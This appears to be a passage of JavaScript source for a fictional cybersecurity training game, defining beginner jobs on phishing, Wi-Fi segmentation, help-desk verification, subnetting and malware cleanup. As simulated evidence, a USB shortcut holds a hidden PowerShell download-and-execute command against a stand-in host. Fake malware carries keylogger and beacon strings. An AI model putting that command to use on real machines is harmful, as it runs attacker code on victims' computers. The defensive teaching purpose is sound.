'use strict';
/* Foundations track (Old Town): orientation, Help desk callouts 1-5, Network setup 1-5 and the certification day.
   Domains end in .hb (Halvern Bay's fictional top-level domain), public IPs come from the documentation ranges
   and phone numbers use the 555-01xx fiction range. */

/* ---------- shared evidence ---------- */
const FND_AUTH=[
['22:01:13','1201','Accepted password for theo','192.0.2.10','51122'],
['22:14:40','1209','Failed password for admin','203.0.113.77','40211'],
['22:14:42','1210','Failed password for admin','203.0.113.77','40215'],
['22:14:45','1211','Failed password for admin','203.0.113.77','40219'],
['22:14:49','1212','Failed password for invalid user root','203.0.113.77','40233'],
['22:15:02','1213','Failed password for admin','203.0.113.77','40240'],
['22:30:10','1230','Failed password for jess','198.51.100.4','61002'],
['22:30:19','1231','Accepted password for jess','198.51.100.4','61010'],
['22:41:55','1244','Failed password for admin','203.0.113.77','40301'],
['22:41:58','1245','Failed password for admin','203.0.113.77','40305'],
['22:42:03','1246','Failed password for invalid user printer','203.0.113.77','40312'],
['23:05:31','1260','Accepted password for theo','192.0.2.10','51190']
].map(r=>`Dec 08 ${r[0]} printsrv sshd[${r[1]}]: ${r[2]} from ${r[3]} port ${r[4]}`).join('\n');
const domainIn=(a,ok)=>ok.includes(a.replace(/^[a-z]+:\/\//,'').replace(/[\/:].*$/,''));
const AUTHPASS='spf=pass; dkim=pass; dmarc=pass';

/* Walt's Windows disk, mounted read-only on the rescue USB */
const WALT_PC=D({
 Users:D({walt:D({
  Desktop:D({'Claim your prize.url':F('[InternetShortcut]\nURL=http://prizeclaim.hb/win'),'Boat log.xlsx':F('(spreadsheet)',{ft:'Microsoft Excel 2007+'})}),
  Downloads:D({'FreeCoupons_Setup.exe':F('MZ\nThis program cannot be run in DOS mode.\nNullsoft Install System v3\nFreeCoupons Toolbar Setup\n',{ft:'PE32 executable (GUI) Intel 80386, for MS Windows, Nullsoft Installer self-extracting archive',date:'Dec  3 19:02'}),'tax-letter.pdf':F('%PDF-1.7',{ft:'PDF document, version 1.7'})}),
  Documents:D({'recipes.docx':F('(document)',{ft:'Microsoft Word 2007+'})}),
  AppData:D({Roaming:D({WinUpdate:D({'svch0st.exe':F('MZ\nThis program cannot be run in DOS mode.\n.text\n.rdata\nGetAsyncKeyState\nInternetOpenUrlA\nhttp://update-check.prizeclaim.hb/gate.php\nkeylog.dat\nSoftware\\Microsoft\\Windows\\CurrentVersion\\Run\nWinUpdate\n',{ft:'PE32 executable (GUI) Intel 80386, for MS Windows',date:'Dec  3 19:03'}),'cfg.dat':F('id=walt-pc-77\ninterval=300\n')}),
   Microsoft:D({Windows:D({Themes:D({})})})}),Local:D({Temp:D({'tmp4F21.tmp':F('')})})})})}),
 Windows:D({System32:D({'svchost.exe':F('MZ\nThis program cannot be run in DOS mode.\nHost Process for Windows Services\n',{ft:'PE32+ executable (GUI) x86-64, for MS Windows'}),'SecurityHealthSystray.exe':F('MZ\nWindows Security notification icon\n',{ft:'PE32+ executable (GUI) x86-64, for MS Windows'})})})});

/* the found USB stick */
const LIB_USB=D({
 'Payroll_Q4_2026.xlsx.lnk':F('L\n..\\..\\..\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\n-w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(\'http://files.quickshare.hb/p.ps1\')"\n%SystemRoot%\\System32\\imageres.dll\nPayroll_Q4_2026.xlsx\n',{ft:'MS Windows shortcut, Item id list present, Points to a file or directory, Has command line arguments, Icon number=1 (spreadsheet icon)',sz:2310}),
 'README.txt':F('If found, please return to the front desk. Reward offered!'),
 Photos:D({'IMG_2041.jpg':F('JFIF',{ft:'JPEG image data, 4032x3024'}),'IMG_2042.jpg':F('JFIF',{ft:'JPEG image data, 4032x3024'})}),
 '.sys':D({'desktop.ini':F('[.ShellClassInfo]\nIconResource=C:\\Windows\\System32\\imageres.dll,-102')})});

/* Tidewater's afternoon capture: one printer shouting SSDP, everyone else doing normal work */
const TP_ROWS=(()=>{let s=4242;const r=()=>(s=(s*16807)%2147483647)/2147483647,ev=[];
 for(let t=.21;t<120;t+=.95+r()*.3){ev.push([t,'10.40.0.50','239.255.255.250','SSDP',344,'NOTIFY * HTTP/1.1  NT: upnp:rootdevice  NTS: ssdp:alive',{sport:1900,dport:1900,x:'NOTIFY * HTTP/1.1 · HOST: 239.255.255.250:1900 · NT: upnp:rootdevice · NTS: ssdp:alive · USN: uuid:prn-lobby-0050 · SERVER: PRN-LOBBY/2.1 UPnP/1.0'}]);
  if(r()<.5)ev.push([t+.011,'10.40.0.50','239.255.255.250','SSDP',356,'NOTIFY * HTTP/1.1  NT: urn:schemas-upnp-org:device:Printer:1',{sport:1900,dport:1900}])}
 for(let t=3.1;t<120;t+=14+r()*4)ev.push([t,'10.40.0.50','224.0.0.251','MDNS',412,'Standard query response PTR PRN-LOBBY._ipp._tcp.local',{sport:5353,dport:5353}]);
 for(let t=9;t<120;t+=40+r()*10)ev.push([t,'10.40.0.51','224.0.0.251','MDNS',398,'Standard query response PTR PRN-STUDIO._ipp._tcp.local',{sport:5353,dport:5353}]);
 for(const [ip,name,dst] of[['10.40.0.21','www.tidewaterprint.hb','198.51.100.20'],['10.40.0.22','assets.proofroom.hb','192.0.2.80'],['10.40.0.23','online.harborcu.hb','203.0.113.9']])
  for(let t=1+r()*8;t<118;t+=14+r()*18){const sp=50000+Math.floor(r()*9000),tp=50000+Math.floor(r()*9000);
   ev.push([t,ip,'10.40.0.1','DNS',74,'Standard query A '+name,{sport:sp,dport:53}]);ev.push([t+.004,'10.40.0.1',ip,'DNS',90,'Standard query response A '+name+' A '+dst,{sport:53,dport:sp}]);
   for(let k=0;k<3;k++)ev.push([t+.03+k*.021,k===1?dst:ip,k===1?ip:dst,'TLSv1.3',k?1400:517,k===0?'Client Hello':'Application Data',{sport:k===1?443:tp,dport:k===1?tp:443}])}
 for(let t=5;t<120;t+=25+r()*10)ev.push([t,'00:1a:2b:3c:4d:23','Broadcast','ARP',42,'Who has 10.40.0.1? Tell 10.40.0.23',{}]);
 ev.sort((a,b)=>a[0]-b[0]);
 return ev.map((e,i)=>Object.assign({no:i+1,time:e[0].toFixed(3),src:e[1],dst:e[2],proto:e[3],len:e[4],info:e[5]},e[6]))})();

/* Fenwick & Day device management */
const FD_DEV=[
 {id:'d-101',asset:'FD-LT-04',user:'ines.f',model:'Aero 14 laptop',os:'Windows 11',enc:'BitLocker',seen:'2 min ago',loc:'Fenwick & Day office'},
 {id:'d-102',asset:'FD-LT-07',user:'owen.d',model:'Aero 14 laptop',os:'Windows 11',enc:'BitLocker',seen:'Dec 8 18:22',loc:'Ferry Terminal, Harbor (Wi-Fi)'},
 {id:'d-103',asset:'FD-LT-09',user:'priya.s',model:'Book Air 13',os:'macOS 15',enc:'FileVault',seen:'12 min ago',loc:'Fenwick & Day office'},
 {id:'d-104',asset:'FD-PH-02',user:'owen.d',model:'Phone 8',os:'Android 15',enc:'Encrypted',seen:'5 min ago',loc:'Old Town'},
 {id:'d-105',asset:'FD-LT-03',user:'owen.d',model:'Aero T4 (retired)',os:'Windows 10',enc:'BitLocker',seen:'Mar 2 2025',loc:'Storage room'}];
const fdFind=x=>FD_DEV.find(d=>d.id===String(x).toLowerCase()||d.asset.toLowerCase()===String(x).toLowerCase());
const fdOut=(d,msg)=>({out:strike(`Out of scope: work order FD-0407 covers FD-LT-07 only, not ${d.asset} (${d.id}).`)+(msg||''),err:true,scope:true});

/* School DNS: dns01 is gone, dns02 answers */
const HP_NAMES={'portal.halvernprimary.hb':'10.30.5.20','www.halvernprimary.hb':'10.30.5.21','dns02.halvernprimary.hb':'10.30.0.10','news.hb':'192.0.2.44'};
const hpName=n=>{n=String(n||'').toLowerCase().replace(/\.$/,'');return n.includes('.')?n:n+'.halvernprimary.hb'};
const hpUp=ip=>['10.30.0.10','10.30.0.1','10.30.5.20','10.30.5.21','127.0.0.1'].includes(ip);

addJobs([
/* ---------- orientation ---------- */
{id:'intro',intro:1,track:'foundations',code:'HBS-0001',name:'Orientation day',site:'Halvern Bay Security',client:'Dee Okafor, director',tx:33,ty:110.5,cash:100,xp:30,rep:2,
 tools:['term'],user:'you',host:'office-laptop',
 brief:'Before you meet clients, Dee wants to see you use a terminal. Someone left the office Wi-Fi passphrase in a hidden note on the old office laptop. Find it so it can be changed.',
 scope:'Internal job HBS-0001. In scope: the old office laptop, your own account. Signed by Dee Okafor.',
 objective:'Find the hidden folder and the Wi-Fi passphrase inside it.',
 tip:'Type commands in the terminal, then log each answer here.',
 fs:D({Documents:D({'welcome.txt':F('Welcome to Halvern Bay Security!\n- Every job has a signed scope. Stay inside it.\n- Read the brief, use the tools, log findings on the right.\n- Old habits: somebody here keeps notes in hidden dot-folders.'),'rota.txt':F('Mon-Fri: callouts in Old Town\nSat: on call')}),
  Downloads:D({'ferry-timetable.pdf':F('(timetable)',{ft:'PDF document, version 1.4'})}),
  '.notes':D({'wifi.txt':F('Office Wi-Fi (HBS-Office)\npassphrase: harbor-lights-77\nTODO: change this, it has not changed since 2023')}),'.bash_history':F('ls\ncd .notes\ncat wifi.txt')}),
 q:[{label:'Name of the hidden folder',ph:'folder name',check:a=>['.notes','~/.notes','notes'].includes(a.replace(/\/$/,'')),ok:'Yes. Names that start with a dot are hidden from a plain ls.'},
    {label:'Office Wi-Fi passphrase',ph:'passphrase',check:a=>a.replace(/[\s_]+/g,'-')==='harbor-lights-77',ok:'Got it. Dee will change it today.'}],
 chips:['ls','ls -a','cd ','cat ','cd ..','pwd','help'],
 hints:['Type ls and press Enter to list the files here.','Hidden files and folders start with a dot. ls -a shows them.','cd .notes moves into the hidden folder. Then cat wifi.txt.','Type the folder name and the passphrase into the Findings boxes and press Submit.'],
 learn:'ls -a shows hidden dot-files, and attackers look there too. A passphrase in a plain text note is not safe however well it is hidden: keep shared passwords in a password manager and change them regularly.'},

/* ---------- Help desk 1: phishing ---------- */
{id:'fnd-hd1',track:'foundations',type:'hd',v:1,code:'GC-0101',name:'Phish at the bakery',site:'Gull & Crumb Bakery',client:'Mara Quell, owner',tx:55.5,ty:110.5,cash:150,xp:40,rep:5,tools:['mail'],
 brief:'Mara got an email saying her BayPay merchant account is on hold. Her tills take card payments through BayPay, so she is worried. She has not clicked anything yet. Check her inbox and tell her what is real.',
 scope:'Work order GC-0101. In scope: read-only access to mara@gullandcrumb.hb. No replies to senders. Signed by Mara Quell.',
 objective:'Find the phishing email, prove it is fake, report it and tell Mara what to do.',
 tip:'Open each email in the Mail tab. Show headers and hover links to inspect them.',
 mail:{box:'mara@gullandcrumb.hb',msgs:[
  {id:'m1',from:'Harbor Mills <orders@harbormills.hb>',subj:'Order HM-4471 confirmed: 12 sacks of bread flour',date:'Tue 07:42',
   hdr:[['Return-Path','<orders@harbormills.hb>'],['Received','from mail.harbormills.hb (198.51.100.23)'],['Authentication-Results','spf=pass smtp.mailfrom=harbormills.hb; dkim=pass header.d=harbormills.hb; dmarc=pass']],
   body:'Hi Mara,\n\nThanks for your order. 12 sacks of strong bread flour will arrive Thursday before 7 AM.\n\nTrack it in your [Harbor Mills account](https://harbormills.hb/orders/4471).\n\nHarbor Mills, Dock Road'},
  {id:'m2',phish:1,from:'BayPay <security@baypay.hb>',subj:'Action required: your merchant account is on hold',date:'Tue 06:12',
   hdr:[['Return-Path','<security@baypay.hb>'],['Reply-To','baypay.support@quickmail.hb'],['Received','from mx7.bulk-sender.hb (203.0.113.45)'],['Authentication-Results','spf=fail (203.0.113.45 is not allowed to send mail for baypay.hb) smtp.mailfrom=baypay.hb; dkim=none (no signature); dmarc=fail (p=quarantine) header.from=baypay.hb']],
   body:'Dear Merchant,\n\nWe detected unusual activity on your BayPay merchant account. To protect you, card payments are on hold.\n\nYou must verify your identity within 24 hours or your account will be closed and pending payouts will be lost.\n\n[Log in to BayPay to verify](http://baypay.hb.secure-check.hb/login)\n\nBayPay Security Team'},
  {id:'m3',from:'Jonah Reyes <jonah@gullandcrumb.hb>',subj:'Rota for next week',date:'Mon 18:30',hdr:[['Authentication-Results','spf=pass; dkim=pass header.d=gullandcrumb.hb; dmarc=pass']],
   body:'Hi Mara,\n\nHere is the rota. I swapped Saturday with Bea, hope that is OK.\n\nJonah',att:[{n:'rota-week-50.pdf',sz:'84 KB',info:'PDF document, 1 page. Sent from inside your own domain, and the checks pass.'}]},
  {id:'m4',from:'BayPay <notices@baypay.hb>',subj:'Your weekly payout is on its way',date:'Mon 09:05',
   hdr:[['Return-Path','<notices@baypay.hb>'],['Received','from out-2.baypay.hb (192.0.2.80)'],['Authentication-Results','spf=pass smtp.mailfrom=baypay.hb; dkim=pass header.d=baypay.hb; dmarc=pass']],
   body:'Hi Mara,\n\nYour payout of $1,284.50 is on its way and should arrive by Wednesday.\n\nSee the details in the BayPay app or at [baypay.hb](https://baypay.hb/payouts).\n\nReminder: BayPay will never ask for your password by email.\n\nBayPay'},
  {id:'m5',from:'Saltmarsh Packaging <accounts@saltmarshpack.hb>',subj:'Invoice INV-2291',date:'Fri 14:20',hdr:[['Authentication-Results','spf=pass smtp.mailfrom=saltmarshpack.hb; dkim=pass header.d=saltmarshpack.hb; dmarc=pass']],
   body:'Hello,\n\nPlease find invoice INV-2291 for 500 cake boxes attached. Payment terms 30 days, same bank details as always.\n\nAccounts, Saltmarsh Packaging',att:[{n:'INV-2291.pdf',sz:'112 KB',info:'PDF document, 2 pages. The sender passes SPF, DKIM and DMARC, and Mara buys from them every month.'}]}]},
 q:[{label:'Report the phishing email',flag:'report',how:'Mail: open it and press Report phish.',done:'Reported',ok:'Reported. That pulls it out of the inbox and warns the team.'},
    {label:"Domain the 'Log in to BayPay' link really goes to",ph:'domain',check:a=>domainIn(a,['secure-check.hb','baypay.hb.secure-check.hb']),ok:'Right: the real domain is secure-check.hb. Read it right to left: baypay.hb is only a subdomain of it.'},
    {label:'Which header result proves BayPay did not send it?',choices:['spf=fail and dmarc=fail for baypay.hb','The subject says Action required','It arrived at 06:12','It has a Received line'],ok:'Yes. The From address is faked: baypay.hb does not allow 203.0.113.45 to send its mail, so SPF and DMARC fail.'},
    {label:'What should Mara do now?',choices:['Report and delete it, and check her account only in the real BayPay app','Reply and ask BayPay if it is real','Click the link to see if the page looks right','Forward it to all staff as a warning'],ok:'Good advice. She checks her account in the real app, never through a link in an email.'}],
 hints:['Open each email. Two of them claim to be from BayPay: compare them.','Press Show headers. Look at the Authentication-Results line: pass or fail?','Hover or tap the Log in link. Read the real address from the right: the domain ends just before the first slash.','The link domain is secure-check.hb. Report the email with the Report phish button.'],
 learn:'A From address can be faked, but the SPF, DKIM and DMARC results in the headers show whether the real domain sent it. Check where a link really goes by reading its domain from the right. Urgency plus a login link is the classic phishing pattern.'},

/* ---------- Network setup 1: guest Wi-Fi ---------- */
{id:'fnd-net1',track:'foundations',type:'net',v:1,code:'KC-0102',name:'Guest Wi-Fi at the café',site:'Kettle & Cog Cafe',client:'Priya Natarajan, owner',tx:38.5,ty:95.5,cash:160,xp:40,rep:5,tools:['cfg'],
 brief:'Kettle & Cog gives customers free Wi-Fi. Right now the guest network has no password and shares a network with the card till. Priya wants guests kept away from the till without losing free Wi-Fi.',
 scope:'Work order KC-0102. In scope: the admin page of the café router KC-GW1. Signed by Priya Natarajan.',
 objective:'Split guest Wi-Fi from the till network and lock it down.',
 tip:'Change the router settings, then press Apply config. Each check turns green when it passes.',
 cfg:{tab:'Router',title:'KC-GW1 · router admin',sub:'Kettle & Cog Cafe',previewT:'Running config',
  groups:[{t:'Wi-Fi: KettleCog-Guest',f:[{k:'gsec',l:'Security',type:'sel',o:['Open (no password)','WPA2-Personal','WPA3-Personal'],v:0},{k:'gpass',l:'Password',type:'txt',v:'',ph:'12 or more characters',h:'Print it on the menu board. Guests type it once.'},
    {k:'gvlan',l:'Network',type:'sel',o:['VLAN 1 · staff and till','VLAN 20 · guest'],v:0},{k:'giso',l:'Client isolation',type:'tog',v:false,h:'Stops guest devices from talking to each other.'}]},
   {t:'Wi-Fi: KettleCog-Staff',f:[{k:'ssec',l:'Security',type:'ro',v:'WPA3-Personal'},{k:'svlan',l:'Network',type:'ro',v:'VLAN 1 · staff and till'}]},
   {t:'Firewall between networks',f:[{k:'fw1',l:'Guest (VLAN 20) to staff and till (VLAN 1)',type:'sel',o:['Allow','Block'],v:0},{k:'fw2',l:'Guest (VLAN 20) to the internet',type:'sel',o:['Allow','Block'],v:0}]}],
  validate:c=>c.v.gsec>0&&String(c.v.gpass).length<8?'WPA2 and WPA3 need a password of at least 8 characters.':'',
  preview:c=>`ssid KettleCog-Guest\n  security ${['open','wpa2-psk','wpa3-sae'][c.v.gsec]}\n  passphrase ${c.v.gpass?'*'.repeat(String(c.v.gpass).length):'(none)'}\n  vlan ${c.v.gvlan?20:1}\n  client-isolation ${c.v.giso?'on':'off'}\nfirewall vlan20 -> vlan1 ${c.v.fw1?'deny':'allow'}\nfirewall vlan20 -> wan ${c.v.fw2?'deny':'allow'}`},
 q:[{label:'Guest Wi-Fi on its own VLAN',flag:'gvlan',how:'Router: set the guest network to VLAN 20, then Apply.',test:c=>c.v.gvlan===1,done:'VLAN 20'},
    {label:'Guest Wi-Fi encrypted, password of 12+ characters',flag:'gsec',how:'Router: pick WPA2 or WPA3 and set a long password.',test:c=>c.v.gsec>0&&String(c.v.gpass).length>=12,done:'Encrypted'},
    {label:'Guests can not reach each other',flag:'giso',how:'Router: turn on client isolation.',test:c=>!!c.v.giso,done:'Isolation on'},
    {label:'Guests blocked from the till, internet still works',flag:'gfw',how:'Router: firewall between networks.',test:c=>c.v.fw1===1&&c.v.fw2===0,done:'Till blocked, web allowed'},
    {label:'Why keep the till off the guest network?',choices:["Card payment systems must not be reachable from customers' devices",'It makes the Wi-Fi faster','Guests prefer a separate network name','The till needs its own Wi-Fi name to print receipts'],ok:'Right. Card industry rules (PCI DSS) expect the card environment to be separated from untrusted networks like guest Wi-Fi.'}],
 hints:['Open the Router tab. Change one setting at a time, then press Apply config.','Move the guest Wi-Fi to VLAN 20 so it is a separate network from the till.','Pick WPA2 or WPA3, type a password of 12 or more characters, and turn on client isolation.','Firewall: block guest to staff and till, but keep guest to internet allowed.'],
 learn:'Segmentation: put guests on their own VLAN, block traffic from it to the business network, and isolate guest devices from each other. Encrypt guest Wi-Fi too, so people nearby can not read the traffic.'},

/* ---------- Help desk 2: password and MFA reset ---------- */
{id:'fnd-hd2',track:'foundations',type:'hd',v:2,code:'BS-0203',name:'Locked-out dentist',site:'Bright Smile Dental',client:'Lena Ortiz, practice manager',tx:58.5,ty:77.5,cash:180,xp:45,rep:5,tools:['chat','term'],strict:1,user:'helpdesk',host:'bs-admin',
 brief:'A caller says he is Dr. Sam Patel, locked out of the practice system with patients waiting. Handle the call, reset the account the right way and set up MFA.',
 scope:'Work order BS-0203 (ticket 5512). In scope: the account spatel only. Any other account is out of scope. Signed by Lena Ortiz.',
 objective:'Verify the caller, reset the password safely and enroll MFA.',
 tip:'Take the call in the Chat tab. Use the Terminal tab for the directory and the account tools.',
 fs:D({'ticket-5512.txt':F('Ticket 5512 · priority high\nCaller: says he is Dr. Sam Patel (user spatel)\nCalling from: 555-0199 (not a number we know)\nProblem: locked out after too many tries, patients waiting\nRequest: reset the password and text it to 555-0199'),
  'directory.csv':F('name,user,role,mobile_on_file,email\nLena Ortiz,lortiz,practice manager,555-0177,lena@brightsmile.hb\nSam Patel,spatel,dentist,555-0142,sam@brightsmile.hb\nAmy Chen,achen,hygienist,555-0163,amy@brightsmile.hb\nRuth Bell,rbell,receptionist,555-0118,ruth@brightsmile.hb'),
  'policy.txt':F('Help desk policy (Bright Smile Dental)\n1. Verify identity before any reset: call the person back on the mobile number on file in directory.csv. Never use a number the caller gives you.\n2. Never send a password by text or email.\n3. Issue a temporary password and force a change at the next login.\n4. MFA: use an authenticator app. SMS codes only if nothing else works.')}),
 cmds:{acct:a=>{const [sub,user,arg]=a,st=SH.job.st,known=['lortiz','spatel','achen','rbell'];
   if(!sub||sub==='help')return{out:'acct show <user>        account status\nacct reset <user>       temporary password, change at next login\nacct mfa <user> <app|sms|email>   enroll MFA'};
   if(!['show','reset','mfa'].includes(sub))return{out:`acct: unknown action ${sub}. Try acct help.`,err:true};
   if(!user)return{out:`usage: acct ${sub} <user>`,err:true};
   if(!known.includes(user))return{out:`acct: no such user ${user}`,err:true};
   if(user!=='spatel')return{out:strike(`Out of scope: ticket 5512 covers spatel only, not ${user}.`),err:true,scope:true};
   if(sub==='show')return{out:`user: spatel (Sam Patel, dentist)\nstatus: ${st.reset?'active, must change password at next login':'LOCKED (5 failed logins today, 07:58-08:03)'}\nmfa: ${st.mfa||'none'}\nmobile on file: 555-0142`};
   if(!hasFlag('verified')){wrongTry();return{out:'Policy: verify the caller first. Call back on the number on file (Chat tab).',err:true}}
   if(sub==='reset'){st.reset=1;flag('reset');return{out:'Account spatel unlocked. Temporary password issued and read out on the verified call.\nMust change password at next login: yes',ok:1}}
   if(!arg)return{out:'usage: acct mfa spatel <app|sms|email>',err:true};
   if(arg==='sms'){wrongTry();return{out:'Policy prefers an authenticator app. SMS codes can be stolen by SIM swapping.',err:true}}
   if(arg==='email'){wrongTry();return{out:'Email codes are weak: anyone who gets into the mailbox gets the second factor too.',err:true}}
   if(arg!=='app')return{out:'usage: acct mfa spatel <app|sms|email>',err:true};
   st.mfa='authenticator app';flag('mfa');return{out:'MFA enrolled for spatel: authenticator app (TOTP). Dr. Patel scanned the setup code on the call.',ok:1}}},
 chat:{tab:'Call',title:'Front desk line · incoming call',sub:'Ticket 5512',who:'Caller',start:'a',nodes:{
  a:{sys:['Incoming call from 555-0199.'],npc:["Hi, this is Dr. Patel. I'm locked out of the practice system and I have patients in 20 minutes.",'Can you just reset it and text the new password to this number, 555-0199?'],
   opts:[{t:'Sure, sending a new password to 555-0199 now.',bad:'Stop. Anyone can say they are Dr. Patel. Never send a password to a number the caller gives you. Check policy.txt.'},
    {t:'What is your date of birth?',bad:'Birthdays are easy to find online, so they prove little. The policy says: call back on the number on file.'},
    {t:"I'll hang up and call you back on the mobile number we have on file.",go:'b'}]},
  b:{npc:['Fine, but please be quick.'],sys:['You end the call. Which number do you dial?'],
   opts:[{t:'Call 555-0199 (the number he called from)',bad:'That is the number the caller gave you, so it proves nothing. Look up the number on file in directory.csv (Terminal tab).'},
    {t:'Call 555-0177',bad:"That is Lena's number, not Dr. Patel's. Check directory.csv in the Terminal tab."},
    {t:'Call 555-0142',go:'c'},
    {t:'Call 555-0163',bad:"That is Amy Chen's number. Check directory.csv in the Terminal tab."}]},
  c:{who:'Dr. Sam Patel (callback)',sys:['Dialing 555-0142, the number on file for spatel...'],npc:["Hello? Yes, it's Sam. Sorry, I typed my password wrong a few times this morning.","I called you from the clinic's spare phone."],flag:'verified',
   opts:[{t:"Thanks, you're verified. I'll reset it now and read you a temporary password. You set your own at first login, then we add an authenticator app.",go:'d'}]},
  d:{who:'Dr. Sam Patel (callback)',npc:['Great, I already have an authenticator app on my phone.'],endText:'Call ended. Finish the reset in the Terminal tab.'}}},
 q:[{label:"Dr. Patel's mobile number on file",ph:'phone number',check:a=>a.replace(/\D/g,'')==='5550142',ok:'Right: 555-0142 is on file. 555-0199 is only what the caller said.'},
    {label:'Verify the caller by calling back',flag:'verified',how:'Chat: call back on the number on file.',done:'Verified on 555-0142'},
    {label:'Reset the password with a forced change',flag:'reset',how:'Terminal: acct reset spatel',done:'Temporary password, change at next login'},
    {label:'Enroll the strongest MFA option',flag:'mfa',how:'Terminal: acct mfa spatel <method>',done:'Authenticator app'}],
 chips:['cat ticket-5512.txt','cat policy.txt','cat directory.csv','grep Patel directory.csv','acct help','acct show spatel','acct reset spatel','acct mfa spatel '],
 hints:['Read policy.txt in the Terminal tab first. It tells you how to verify a caller.','grep Patel directory.csv shows the mobile number on file. That is the number to call back.','In the Call tab, say you will call back, then dial the number on file.','After the callback, run acct reset spatel and then acct mfa spatel app.'],
 learn:'Help desks are a favourite target for social engineering. Verify identity through a channel you already trust (call back the number on file), never send passwords by text or email, force a password change, and prefer an authenticator app to SMS codes.'},

/* ---------- Network setup 2: subnetting ---------- */
{id:'fnd-net2',track:'foundations',type:'net',v:2,code:'SA-0204',name:'Subnets for the architects',site:'Saltmarsh Architects',client:'Hollis Crane, office manager',tx:11,ty:59.5,cash:180,xp:45,rep:5,tools:['term'],user:'tech',host:'sa-laptop',
 brief:'Saltmarsh Architects is splitting its flat office network so the studio, the meeting rooms, admin and the printers each get their own subnet. Hollis needs the numbers before the installer arrives.',
 scope:'Work order SA-0204. In scope: planning on your own laptop. No live changes. Signed by Hollis Crane.',
 objective:'Split 192.168.40.0/24 into four equal subnets and work out the key numbers.',
 fs:D({'request.txt':F('From Hollis:\nThe internet router gives us 192.168.40.0/24.\nWe need four separate networks of the same size, in this order:\n  1. Studio (30 desks)\n  2. Meeting rooms (10 devices)\n  3. Admin (12 devices)\n  4. Printers and servers (8 devices)\nThe first usable address in each subnet is its gateway.'),
  'cheatsheet.txt':F('CIDR   mask               block  usable hosts\n/24    255.255.255.0       256    254\n/25    255.255.255.128     128    126\n/26    255.255.255.192      64     62\n/27    255.255.255.224      32     30\n/28    255.255.255.240      16     14\n\nSplitting a /24 into 2^n equal parts adds n bits to the prefix.\nEach subnet starts at a multiple of its block size.\nNetwork address = first address. Broadcast = last address.\nUsable hosts = block size - 2.\nUse calc for the maths, for example: calc 256/4')}),
 q:[{label:'Prefix length for four equal subnets',ph:'for example /27',check:a=>['/26','26'].includes(a.replace(/\s/g,'')),ok:'Right: four subnets need 2 extra bits, so /24 becomes /26.'},
    {label:'Subnet mask for that prefix',ph:'mask',check:['255.255.255.192'],ok:'Correct: 255.255.255.192.'},
    {label:'Usable hosts per subnet',ph:'number',check:['62'],ok:'Yes: 64 addresses minus the network and broadcast addresses. The 30-desk studio fits.'},
    {label:'Network address of subnet 3 (Admin)',ph:'IP address',check:a=>['192.168.40.128','192.168.40.128/26'].includes(a.replace(/\s/g,'')),ok:'Right: the subnets start at .0, .64, .128 and .192.'},
    {label:'Gateway (first usable address) of subnet 2 (Meeting rooms)',ph:'IP address',check:['192.168.40.65'],ok:'Correct: subnet 2 is 192.168.40.64/26, so the first usable address is .65.'}],
 chips:['cat request.txt','cat cheatsheet.txt','calc 256/4','calc 256-192','calc 64*2'],
 hints:['Read request.txt, then cheatsheet.txt.','Four equal parts is 2^2, so add 2 bits: /24 becomes /26. The cheatsheet row for /26 gives the mask and the usable hosts.','Each /26 is a block of 64 addresses: subnet 1 starts at .0, subnet 2 at .64, subnet 3 at .128, subnet 4 at .192.','Subnet 2 starts at 192.168.40.64, its network address. The first usable address is one more: .65.'],
 learn:'Subnetting splits one network into smaller ones: each extra prefix bit halves the block. A /26 has 64 addresses and 62 usable hosts, and subnets start at multiples of the block size. Separate subnets let you put firewall rules between departments.'},

/* ---------- Help desk 3: malware cleanup ---------- */
{id:'fnd-hd3',track:'foundations',type:'hd',v:3,code:'RW-0305',name:'Pop-ups at Ropewalk Flats',site:'Ropewalk Flats',client:'Walt Ferris, retired harbor pilot',tx:14.5,ty:95.5,cash:200,xp:50,rep:6,tools:['term'],user:'tech',host:'rescue-usb',
 brief:"Walt's home PC shows prize pop-ups and runs slowly. You booted it from your rescue USB so nothing on its disk can run while you look. His Windows disk is mounted read-only at /mnt/walt-pc.",
 scope:"Work order RW-0305. In scope: Walt's PC, read-only, from the rescue USB. Signed by Walt Ferris.",
 objective:'Find the malware, how it starts with Windows and where it reports to.',
 root:D({home:D({tech:D({'notes.txt':F('Rescue USB checklist\n1. Never boot the infected Windows while you look.\n2. startups --offline /mnt/walt-pc lists everything that starts with Windows.\n3. Check unsigned entries first. Malware loves names that look like Windows files.\n4. file <path> says what a file really is. strings <path> shows readable text inside it.')})}),mnt:D({'walt-pc':WALT_PC})}),home:['home','tech'],
 cmds:{startups:a=>{if(!a.join(' ').includes('/mnt/walt-pc'))return{out:'usage: startups --offline /mnt/walt-pc',err:true};
  return{out:'Startup entries (offline) · /mnt/walt-pc\nLOCATION                      ENTRY           SIGNED  IMAGE PATH\nHKLM\\...\\CurrentVersion\\Run    SecurityHealth  yes     C:\\Windows\\System32\\SecurityHealthSystray.exe\nHKLM\\...\\CurrentVersion\\Run    AudioService    yes     C:\\Program Files\\Audio\\AudioService64.exe\nHKCU\\...\\CurrentVersion\\Run    CloudDrive      yes     C:\\Users\\walt\\AppData\\Local\\CloudDrive\\CloudDrive.exe\nHKCU\\...\\CurrentVersion\\Run    WinUpdate       NO      C:\\Users\\walt\\AppData\\Roaming\\WinUpdate\\svch0st.exe\nTask \\Microsoft\\Windows\\Defrag ScheduledDefrag yes     C:\\Windows\\System32\\defrag.exe'}},
  sha256sum:a=>{const {n}=shGet(a[0]||'');if(!n||n.d)return{out:'usage: sha256sum <file>',err:true};let h=2166136261;for(const ch of shText(n))h=Math.imul(h^ch.charCodeAt(0),16777619)>>>0;let o='';for(let k=0;k<8;k++){h=Math.imul(h^k,2654435761)>>>0;o+=h.toString(16).padStart(8,'0')}return{out:o+'  '+a[0]}}},
 q:[{label:'File name of the malware',ph:'file name',check:['svch0st.exe'],no:'Look closely at the letters: is that an o or a zero? And where does the file live?',ok:'Yes. svch0st with a zero pretends to be svchost.exe, but it lives in AppData, not System32.'},
    {label:'Name of the startup entry that relaunches it',ph:'entry name',check:['winupdate'],ok:'Right: the unsigned WinUpdate Run key starts it at every login.'},
    {label:'Domain it reports to',ph:'domain',check:a=>domainIn(a,['prizeclaim.hb','update-check.prizeclaim.hb']),ok:'Correct. Block prizeclaim.hb on his router too.'},
